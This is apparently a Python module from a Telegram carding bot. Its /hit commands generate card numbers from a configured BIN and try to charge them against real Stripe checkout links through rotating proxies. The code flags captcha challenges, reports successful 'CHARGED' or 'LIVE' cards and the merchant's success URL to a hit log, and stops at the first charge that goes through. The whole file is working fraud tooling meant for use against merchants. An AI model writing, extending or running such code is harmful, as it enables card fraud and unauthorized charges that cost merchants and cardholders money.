import json, re, time, html
from telethon import events
import config, utils
from utils import sbold, format_hit_log, send_hit_log
from Api.stripe import AsyncStripeChecker, generate_card

BINS_FILE = "Data/bins.json"

STATUS_LABELS = {
    "CHARGED": "𝐂𝐡𝐚𝐫𝐠𝐞𝐝 💎", "LIVE": "𝐋𝐢𝐯𝐞 ✅", "3DS": "𝟑𝐃𝐒",
    "HCAPTCHA": "𝐇𝐜𝐚𝐩𝐭𝐜𝐡𝐚", "DECLINED": "𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝", "ERROR": "𝐄𝐫𝐫𝐨𝐫"
}

def format_msg(raw):
    if not raw:
        return ""
    raw_lower = raw.lower()
    if "requires_action" in raw_lower:
        return "requires_action"
    if " - " in raw:
        c, d = raw.split(" - ", 1)
        return f"{c.lower()} - {d.capitalize()}"
    if ": " in raw:
        c, d = raw.split(": ", 1)
        return f"{c.lower()}: {d.capitalize()}"
    return raw.capitalize()

def load_bins():
    try:
        with open(BINS_FILE) as f:
            return json.load(f)
    except:
        return []

def register(client):
    for hit_num in range(1, 6):
        pattern = fr'^/hit{hit_num}(\s|$|@)'
        @client.on(events.NewMessage(pattern=pattern))
        async def hit_command(event, n=hit_num):
            if not utils.is_authorized(event):
                return
            uid = event.sender_id
            if not utils.is_admin(uid):
                await event.reply("You dont have permission to use this command!!")
                return

            bins = load_bins()
            bin_entry = next((b for b in bins if b["id"] == n), None)
            if not bin_entry:
                await event.reply(f"No BIN configured for hit{n} in Data/bins.json")
                return
            bin_code = bin_entry["bin"]

            _, proxy_raw = utils.get_proxy_dict()
            if not proxy_raw:
                await event.reply(utils.premium_emoji(
                    "𝗡𝗼 𝗣𝗿𝗼𝘅𝗶𝗲𝘀 ⚠️\n"
                    "━━━━━━━━━━━━━━━━━━━━\n"
                    "╰ 𝙋𝙡𝙚𝙖𝙨𝙚 𝙖𝙙𝙙 𝙮𝙤𝙪𝙧 𝙥𝙧𝙤𝙭𝙞𝙚𝙨 𝙛𝙞𝙧𝙨𝙩\n"
                    "╰ 𝙐𝙨𝙚: /proxy add"
                ), parse_mode='html')
                return

            args = event.text.split()
            if len(args) < 2:
                await event.reply(utils.premium_emoji(
                    f"{sbold('Usage')}\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"┗ `/hit{n} <checkout> [attempt]`\n\n"
                    f"{sbold(f'Generate & check cards from BIN {bin_code}.')}"
                ), parse_mode='html')
                return

            url = args[1]
            if not any(x in url for x in ["checkout.stripe.com", "buy.stripe.com", "cs_live"]):
                await event.reply(utils.premium_emoji(
                    f"{sbold('Invalid URL')} ⚠️\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"The URL you entered is not supported.\n"
                    f"Only Stripe checkout links are allowed.\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"{sbold('URL must contain:')}\n"
                    f"checkout.stripe.com\n"
                    f"buy.stripe.com\n"
                    f"cs_live\n"
                    f"━━━━━━━━━━━━━━━━━━━━"
                ), parse_mode='html')
                return

            count = 10
            if len(args) > 2:
                try:
                    count = int(args[2])
                    if count < 1: count = 1
                    if count > 20: count = 20
                except:
                    count = 10

            status_msg = await event.reply(utils.premium_emoji(
                f"{sbold('RIP')}\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"{sbold('Fetching checkout details...')}\n"
                f"━━━━━━━━━━━━━━━━━━━━"
            ), parse_mode='html')

            cards = [generate_card(bin_code) for _ in range(count)]
            t0 = time.time()

            checker = AsyncStripeChecker(url, proxy_raw)
            try:
                await checker.init_session()
                if not await checker.prefetch():
                    await client.edit_message(event.chat_id, status_msg.id,
                        "[✗] Failed to extract checkout details.", parse_mode='html')
                    return

                def get_header(has_charged):
                    m = html.escape(checker.merchant)
                    h = (
                        f"{sbold('RIP')}\n"
                        f"━━━━━━━━━━━━━━━━━━━━\n"
                        f"{sbold('Site')}: {m}\n"
                    )
                    if has_charged and checker.success_url and checker.success_url != "N/A":
                        h += f"{sbold('Success Url')}: <a href='{checker.success_url}'>Click Here</a>\n"
                    h += (
                        f"{sbold('Amount')}: {checker.amount_str}\n"
                        f"{sbold('Cards')}: {count}\n"
                        f"{sbold('BIN')}: {bin_code}\n"
                        f"━━━━━━━━━━━━━━━━━━━━\n"
                    )
                    return h

                has_charged = False
                card_results = ""

                try:
                    await client.edit_message(event.chat_id, status_msg.id,
                        get_header(False) + sbold("Hitting in progress..."),
                        parse_mode='html', link_preview=False)
                except:
                    pass

                for idx, c in enumerate(cards, 1):
                    start_t = time.time()
                    res = await checker.charge_card(c)
                    elapsed = round(time.time() - start_t, 2)

                    if res["status"] == "HCAPTCHA":
                        res["message"] = "Captcha Detected"

                    st = res.get("status", "ERROR")
                    label = STATUS_LABELS.get(st, "Error")
                    msg_raw = res.get("message", "")
                    fmsg = format_msg(msg_raw)
                    msg_safe = html.escape(fmsg)

                    if st == "CHARGED":
                        has_charged = True

                    card_results += (
                        f"{sbold(f'Card #{idx}')}:\n"
                        f"<code>{html.escape(c['full'])}</code>\n"
                        f"{sbold('Status')}: {label}\n"
                        f"{sbold('Response')}: {sbold(msg_safe)}\n"
                        f"{sbold('Time')}: {elapsed}s\n"
                        f"━━━━━━━━━━━━━━━━━━━━\n"
                    )

                    full = get_header(has_charged) + card_results
                    if len(full) < 4000:
                        try:
                            await client.edit_message(event.chat_id, status_msg.id, full,
                                parse_mode='html', link_preview=False)
                        except:
                            pass

                    if st in ("CHARGED", "LIVE"):
                        tag = "💎" if st == "CHARGED" else "✅"
                        label2 = "CHARGED" if st == "CHARGED" else "LIVE"
                        log_text = format_hit_log(checker.merchant, msg_raw, checker.amount_str,
                            f"<a href=\"tg://user?id={uid}\">{html.escape(sbold(event.sender.first_name or ''))}</a> [ADMIN]", tag, label2)
                        await send_hit_log(client, log_text)
                        if st == "CHARGED":
                            break

                final_footer = f"╰ {sbold('All cards processed successfully')}\n{sbold('Req By')}: <a href=\"tg://user?id={uid}\">{html.escape(sbold(event.sender.first_name or ''))}</a>"
                final_text = get_header(has_charged) + card_results + final_footer
                if len(final_text) < 4000:
                    try:
                        await client.edit_message(event.chat_id, status_msg.id, final_text,
                            parse_mode='html', link_preview=False)
                    except:
                        pass
            finally:
                await checker.close()
                utils.release_proxy(proxy_raw)
